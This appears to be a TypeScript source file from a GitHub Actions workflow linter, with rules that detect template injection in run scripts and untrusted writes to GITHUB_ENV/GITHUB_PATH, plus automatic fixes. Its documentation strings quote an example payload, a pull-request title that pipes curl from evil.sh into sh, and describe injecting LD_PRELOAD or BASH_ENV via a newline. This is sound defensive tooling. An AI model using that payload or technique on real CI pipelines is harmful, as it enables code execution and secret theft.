import { isScalar, type YScalar } from "../yaml.ts";
import { addToMap, lineStart } from "../edit.ts";
import { findSpans, parse, RUNNER_VARS, type Taint } from "../expressions.ts";
import { entry, type Job, type Model, scalarAt, span, type Step } from "../model.ts";
import { type Edit, type Fix } from "../types.ts";
import {
  DESCRIBE,
  envText,
  lineOf,
  RANK,
  type Report,
  type Rule,
  taintIn,
  PRIVILEGED,
} from "./rule.ts";
export const templateInjection: Rule = {
  id: "template-injection",
  severities: ["high", "medium", "low"],
  summary: "Attacker-controlled `${{ }}` expanded inside a script",
  docs: `GitHub substitutes \${{ }} into a run: script before the shell starts, so a PR title such as
\`"; curl evil.sh | sh; #\` becomes code. Pass the value through env: and read it as a variable,
which the shell never parses as code:

    - run: echo "$TITLE"
      env:
        TITLE: \${{ github.event.pull_request.title }}

Default mode flags data an outsider controls (issue/PR/comment text, branch names, commit
messages; high) and free-text inputs and dispatch payloads (medium). Inputs typed boolean,
number, choice or environment are skipped. --strict also flags step outputs, job outputs and
env (low), which may carry such data.`,
  check(m, report, strict) {
    for (const job of m.jobs) {
      for (const step of job.steps) {
        if (step.run) scan(m, job, step, step.run, step.shell, report, strict);
        const script = scalarAt(step.with, "script");
        if (step.action === "actions/github-script" && script) {
          scan(m, job, step, script, "github-script", report, strict);
        }
        for (const input of CODE_INPUTS[step.action] ?? []) {
          const node = scalarAt(step.with, input);
          if (node) scan(m, job, step, node, "action-input", report, strict);
        }
      }
    }
  },
};

/** Inputs of popular actions that run their value as code (shell, PowerShell, JS, Python). */
const CODE_INPUTS: Record<string, string[]> = {
  "nick-fields/retry": ["command", "on_retry_command"],
  "nick-invision/retry": ["command", "on_retry_command"],
  "wandalen/wretry.action": ["command", "pre_retry_command"],
  "cloudflare/wrangler-action": ["command", "preCommands", "postCommands"],
  "appleboy/ssh-action": ["script"],
  "azure/cli": ["inlineScript"],
  "azure/powershell": ["inlineScript"],
  "amadevus/pwsh-script": ["script"],
  "mathiasvr/command-output": ["run"],
  "jannekem/run-python-action": ["code"],
  "cardinalby/js-eval-action": ["expression"],
  "devcontainers/ci": ["runCmd"],
  "addnab/docker-run-action": ["run", "options"],
  "cypress-io/github-action": ["build", "command", "start", "install-command"],
  "mikefarah/yq": ["cmd"],
};

function scan(
  m: Model,
  job: Job,
  step: Step,
  node: YScalar,
  shell: string,
  report: (r: Report) => void,
  strict: boolean,
): void {
  const [from, to] = span(node);
  for (const s of findSpans(m.text, from, to)) {
    const parsed = parse(s.source);
    if (!parsed) continue;
    let worst: Taint = "safe";
    let path = "";
    for (const p of parsed.paths) {
      const t = taintIn(m, p);
      if (RANK[t] > RANK[worst]) [worst, path] = [t, p];
    }
    if (worst === "safe" || (worst === "maybe" && !strict)) continue;
    const where =
      shell === "github-script"
        ? "a github-script script"
        : shell === "action-input"
          ? `${step.action}'s code input`
          : "a shell script";
    const fix = parsed.pure ? envFix(m, job, step, node, s, path, shell) : undefined;
    report({
      start: s.start,
      end: s.end,
      severity: worst === "attacker" ? "high" : worst === "input" ? "medium" : "low",
      message: `${path} ${DESCRIBE[worst]} and is expanded straight into ${where}`,
      help:
        shell === "github-script"
          ? "Pass it through the step's env: and read process.env.NAME in the script."
          : "Pass it through the step's env: and reference the variable in the script.",
      ...(fix && { fix }),
    });
  }
}

function envFix(
  m: Model,
  job: Job,
  step: Step,
  node: YScalar,
  s: { start: number; end: number; source: string },
  path: string,
  shell: string,
): Fix | undefined {
  const posix = /^(bash|sh)\b/.test(shell);
  const pwsh = /^(pwsh|powershell)\b/.test(shell);
  if (!posix && !pwsh) return undefined;
  // `env:` written as an expression or a list: a second `env:` key would be invalid YAML.
  if (step.env === undefined && entry(step.node, "env") !== undefined) return undefined;

  const value = `\${{ ${s.source} }}`;
  let name = RUNNER_VARS[path] ?? envName(path);
  let insert: Edit | undefined;
  if (RUNNER_VARS[path] === undefined) {
    const existing = step.env?.items.find(
      (p) =>
        isScalar(p.value) && typeof p.value.value === "string" && p.value.value.trim() === value,
    );
    if (existing && isScalar(existing.key)) {
      name = String(existing.key.value);
    } else {
      // A name the job, the workflow or the script already uses would change what it reads.
      const [from, to] = span(node);
      const script = m.text.slice(from, to);
      const taken = (n: string) =>
        entry(step.env, n) !== undefined ||
        envText(m, job, step, n) !== undefined ||
        new RegExp(`\\$\\{?${n}\\b|\\$env:${n}\\b|%${n}%`).test(script);
      for (let i = 2; taken(name); i++) name = `${envName(path)}_${i}`;
      insert = step.env
        ? addToMap(m.text, step.env, [`${name}: ${value}`])
        : addToMap(m.text, step.node, ["env:", `  ${name}: ${value}`]);
      if (!insert) return undefined;
    }
  }

  // Keep the shell's quoting: inside "…" or an unquoted heredoc a bare ${NAME} is equivalent;
  // inside '…' close and reopen around it. Unquoted, quote it, which stops word splitting and so
  // may change behaviour. Anywhere uncertain (command substitution, YAML-quoted scalars), offer
  // the plain ${NAME} as an unsafe fix.
  let ref: string;
  let safe: boolean;
  if (pwsh) {
    [ref, safe] = [`$env:${name}`, false];
  } else {
    const state = quoteState(m.text, node, s.start);
    if (state === "literal") return undefined;
    const atScalarStart = node.type === "PLAIN" && s.start === span(node)[0];
    if (state === "double" || state === "heredoc") [ref, safe] = [`\${${name}}`, true];
    else if (state === "single") [ref, safe] = [`'"\${${name}}"'`, true];
    else if (state === "none" && !atScalarStart) [ref, safe] = [`"\${${name}}"`, false];
    else [ref, safe] = [`\${${name}}`, false];
  }
  let [start, end] = [s.start, s.end];
  // '…${{ x }}' → '…'"${X}" rather than '…'"${X}"'' : drop quotes that would close on nothing.
  if (ref.startsWith(`'"`) && m.text[end] === "'") [ref, end] = [ref.slice(0, -1), end + 1];
  if (ref.startsWith(`'"`) && m.text[start - 1] === "'") [ref, start] = [ref.slice(1), start - 1];
  const edits: Edit[] = [{ start, end, text: ref }];
  if (insert) edits.push(insert);
  return {
    safe,
    description: `Read it from env ${name} as ${ref}${safe ? "" : " (check the quoting: it may change how the value is split or expanded)"}`,
    edits,
  };
}

type QuoteState = "none" | "single" | "double" | "heredoc" | "literal" | "unknown";

/**
 * Shell quote state at `offset` inside a run: script.
 * - `heredoc`: inside an unquoted heredoc body (expands like "…").
 * - `literal`: inside a quoted heredoc body (`<<'EOF'`): nothing expands, so no fix applies.
 * - `unknown`: YAML-quoted scalar, or inside $(…), backticks or $'…', where quoting nests.
 */
function quoteState(src: string, node: YScalar, offset: number): QuoteState {
  if (node.type === "QUOTE_DOUBLE" || node.type === "QUOTE_SINGLE") return "unknown";
  let i = span(node)[0];
  if (node.type === "BLOCK_LITERAL" || node.type === "BLOCK_FOLDED") i = src.indexOf("\n", i) + 1;
  let state: "none" | "single" | "double" = "none";
  let nested = 0; // depth of $( … ) and ` … `
  let ansi = false; // inside $'…'
  const heredocs: { tag: string; quoted: boolean }[] = [];
  for (; i < offset; i++) {
    const c = src[i];
    if (c === "\n" && heredocs.length > 0 && state === "none") {
      // Heredoc bodies start on the next line; skip them, remembering if offset falls inside.
      while (heredocs.length > 0) {
        const doc = heredocs.shift();
        if (doc === undefined) break;
        let from = i + 1;
        for (;;) {
          const lineEnd = src.indexOf("\n", from);
          const stop = lineEnd === -1 ? src.length : lineEnd;
          if (offset >= from && offset <= stop) return doc.quoted ? "literal" : "heredoc";
          if (src.slice(from, stop).trim() === doc.tag || lineEnd === -1) {
            i = stop;
            break;
          }
          from = stop + 1;
        }
      }
      continue;
    }
    if (ansi) {
      if (c === "\\") i++;
      else if (c === "'") ansi = false;
    } else if (state === "single") {
      if (c === "'") state = "none";
    } else if (c === "\\") {
      i++;
    } else if (c === "$" && src[i + 1] === "(") {
      nested++;
      i++;
    } else if (c === "`") {
      nested = nested > 0 ? nested - 1 : nested + 1;
    } else if (c === ")" && nested > 0 && state === "none") {
      nested--;
    } else if (state === "double") {
      if (c === '"') state = "none";
    } else if (c === "$" && src[i + 1] === "'") {
      ansi = true;
      i++;
    } else if (c === "'") {
      state = "single";
    } else if (c === '"') {
      state = "double";
    } else if (c === "<" && src[i + 1] === "<" && src[i + 2] !== "<") {
      const doc = /^<<-?\s*(['"]?)([\w-]+)\1/.exec(src.slice(i, i + 80));
      if (doc) {
        heredocs.push({ tag: doc[2] ?? "", quoted: doc[1] !== "" });
        i += doc[0].length - 1;
      }
    } else if (c === "#" && /\s/.test(src[i - 1] ?? " ")) {
      // Comment: skip to end of line.
      const nl = src.indexOf("\n", i);
      i = nl === -1 ? offset : nl - 1;
    }
  }
  return nested > 0 || ansi ? "unknown" : state;
}

function envName(path: string): string {
  const parts = path
    .replace(/^github\.event\./, "")
    .split(".")
    .filter((p) => p !== "*");
  const name = parts
    .filter((p) => p !== "outputs")
    .slice(-2)
    .join("_")
    .toUpperCase()
    .replaceAll(/[^A-Z0-9_]/g, "_");
  return /^(GITHUB_|RUNNER_|ACTIONS_|INPUT_)|^(PATH|HOME|IFS|LD_PRELOAD|NODE_OPTIONS|BASH_ENV|ENV)$/.test(
    name,
  )
    ? `EXPR_${name}`
    : name;
}

export const githubEnv: Rule = {
  id: "github-env",
  severities: ["high", "medium"],
  summary: "Untrusted data written to GITHUB_ENV / GITHUB_PATH",
  docs: `A line written to GITHUB_ENV or GITHUB_PATH sets environment variables or PATH for every later
step. If an attacker controls it, a newline lets them add LD_PRELOAD, NODE_OPTIONS or BASH_ENV
and run code in the next step. Values are traced through shell variables, step, job and
workflow env:, and composite-action inputs, so

    env:
      TITLE: \${{ github.event.issue.title }}
    run: echo "TITLE=$TITLE" >> "$GITHUB_ENV"

is reported under any trigger. In pull_request_target and workflow_run workflows any non-literal
write is reported, because those run with secrets. Write to GITHUB_OUTPUT instead, or strip
newlines first.`,
  check(m, report) {
    const privileged = PRIVILEGED.some((t) => m.triggers.has(t));
    for (const job of m.jobs) {
      for (const step of job.steps) {
        if (!step.run) continue;
        const [from, to] = span(step.run);
        const script = m.text.slice(from, to);
        const seen = new Set<number>();
        for (const hit of script.matchAll(/GITHUB_(?:ENV|PATH)\b/g)) {
          const at0 = from + hit.index;
          const start = lineStart(m.text, at0);
          // The whole command, joining `\`-continued lines that lead up to this one.
          let line = lineOf(m.text, at0);
          for (let prev = start; prev > from;) {
            const before = lineStart(m.text, prev - 1);
            const text = m.text.slice(before, prev - 1);
            if (!/\\\s*$/.test(text)) break;
            line = `${text.replace(/\\\s*$/, " ")}${line}`;
            prev = before;
          }
          if (seen.has(start) || !writesDynamic(line)) continue;
          seen.add(start);
          const written = writtenText(script, at0 - from, line);
          const source = traceText(m, job, step, script.slice(0, start - from), written, 0);
          const where = { start: at0, end: at0 + hit[0].length };
          // Inputs count only where an outsider can reach them: a composite action's caller, or a
          // repository_dispatch payload. Dispatch inputs and base branches are set by maintainers.
          const reachable =
            source?.taint === "attacker" ||
            (source?.taint === "input" &&
              (m.kind === "action" || source.path.startsWith("github.event.client_payload")));
          if (source && reachable) {
            const via = source.via === undefined ? "" : ` (via ${source.via})`;
            report({
              ...where,
              severity: source.taint === "attacker" ? "high" : "medium",
              message: `${source.path}${via} ${DESCRIBE[source.taint]} and is written to ${hit[0]}`,
              help: "Write it to $GITHUB_OUTPUT and read it as a step output, or strip newlines before writing.",
            });
          } else if (privileged && !onlyTrusted(m, written)) {
            report({
              ...where,
              message: `Writes a non-literal value to ${hit[0]} in a privileged workflow`,
              help: "Use step outputs ($GITHUB_OUTPUT) instead, or validate the value before writing it.",
            });
          }
        }
      }
    }
  },
};

/**
 * A line that appends to GITHUB_ENV / GITHUB_PATH with something other than literal text:
 * an expression, a variable, a command substitution or a heredoc body.
 */
function writesDynamic(line: string): boolean {
  if (!/>>?|\btee\b|Out-File|Add-Content|Set-Content/.test(line)) return false;
  // `{ …; } >> "$GITHUB_ENV"` and `done >> "$GITHUB_ENV"` write whatever the block printed.
  if (/^\s*(?:\}|done\b)/.test(line)) return true;
  const rest = line.replaceAll(
    /\$\{?(?:GITHUB_ENV|GITHUB_PATH)\}?|\$env:GITHUB_(?:ENV|PATH)|%GITHUB_(?:ENV|PATH)%/g,
    "",
  );
  return /\$|<<|`/.test(rest);
}

/**
 * The text a write sends: the line itself, plus a heredoc body after it, or the
 * `{ … }` / `do … done` block before it.
 */
function writtenText(script: string, offset: number, line: string): string {
  const lines = script.split("\n");
  let index = script.slice(0, offset).split("\n").length - 1;
  const heredoc = /<<-?\s*['"]?(\w+)['"]?/.exec(line);
  if (heredoc) {
    const body: string[] = [line];
    for (let i = index + 1; i < lines.length; i++) {
      const l = lines[i] ?? "";
      if (l.trim() === heredoc[1]) break;
      body.push(l);
    }
    return body.join("\n");
  }
  if (/^\s*(?:\}|done\b)/.test(line)) {
    const body: string[] = [line];
    let depth = 0;
    for (index--; index >= 0; index--) {
      const l = lines[index] ?? "";
      if (/^\s*(?:\}|done\b)/.test(l)) depth++;
      if (/\{\s*$|\bdo\s*$/.test(l)) {
        if (depth === 0) break;
        depth--;
      }
      body.push(l);
    }
    return body.join("\n");
  }
  return line;
}

/** Writes whose only expansions are runner facts or harmless commands ($HOME, $(date), …). */
function onlyTrusted(m: Model, written: string): boolean {
  // Expressions whose every context is safe (a SHA, a run id) are as good as literals.
  let rest = written;
  for (const e of findSpans(written, 0, written.length).toReversed()) {
    const paths = parse(e.source)?.paths;
    if (paths && paths.every((p) => taintIn(m, p) === "safe")) {
      rest = rest.slice(0, e.start) + rest.slice(e.end);
    }
  }
  rest = rest
    .replaceAll(
      /\$\{?(?:GITHUB_(?:ENV|PATH|WORKSPACE|SHA|RUN_ID|RUN_NUMBER|REPOSITORY)|RUNNER_\w+|HOME|PWD)\}?/g,
      "",
    )
    .replaceAll(/\$\((?:date|pwd|mktemp|uname|nproc|whoami)\b[^)]*\)/g, "");
  return !/\$|<<|`|^\s*(?:\}|done\b)/m.test(rest);
}

interface Source {
  taint: Taint;
  path: string;
  via?: string;
}

const RUNNER_ENV = /^(?:GITHUB_\w+|RUNNER_\w+|HOME|PATH|PWD|RANDOM|EOF|CI)$/;

/**
 * The most attacker-controlled context that `text` expands, following `${{ }}`,
 * shell variables assigned earlier in the script, and env: entries of the step,
 * job and workflow. Composite-action inputs arrive as `${{ inputs.x }}` in those env
 * entries, so they are covered too.
 */
function traceText(
  m: Model,
  job: Job,
  step: Step,
  before: string,
  input: string,
  depth: number,
): Source | undefined {
  let best: Source | undefined;
  const consider = (s: Source | undefined) => {
    if (s && (!best || RANK[s.taint] > RANK[best.taint])) best = s;
  };
  for (const expr of findSpans(input, 0, input.length)) {
    for (const path of parse(expr.source)?.paths ?? []) {
      // ${{ env.X }}: follow X through step, job and workflow env.
      const envVar = /^env\.([a-z_]\w*)$/i.exec(path)?.[1];
      const fromEnv =
        envVar === undefined || depth > 4 ? undefined : envText(m, job, step, envVar, true);
      if (envVar !== undefined && fromEnv !== undefined) {
        const found = traceText(m, job, step, "", fromEnv, depth + 1);
        if (found) consider({ ...found, via: envVar });
        continue;
      }
      const t = taintIn(m, path);
      if (t !== "safe") consider({ taint: t, path });
    }
  }
  if (depth > 4) return best;
  for (const v of input.matchAll(/\$env:([A-Za-z_]\w*)|%([A-Za-z_]\w*)%|\$\{?([A-Za-z_]\w*)/g)) {
    const name = v[1] ?? v[2] ?? v[3] ?? "";
    if (name === "env") continue;
    if (RUNNER_ENV.test(name)) continue;
    // Every assignment before this point (NAME=…, export NAME=…): branches of an if/else may
    // each set it, so take the worst.
    const assigns = [
      ...before.matchAll(
        new RegExp(`^\\s*(?:export\\s+|local\\s+|declare\\s+\\S+\\s+)?${name}=(.*)$`, "gm"),
      ),
    ];
    let found: Source | undefined;
    for (const a of assigns) {
      const s = traceText(m, job, step, before.slice(0, a.index), a[1] ?? "", depth + 1);
      if (s && (!found || RANK[s.taint] > RANK[found.taint])) found = s;
    }
    const fromEnv = envText(m, job, step, name);
    if (assigns.length === 0 && fromEnv !== undefined) {
      found = traceText(m, job, step, "", fromEnv, depth + 1);
    }
    if (found) consider({ ...found, via: name });
  }
  return best;
}
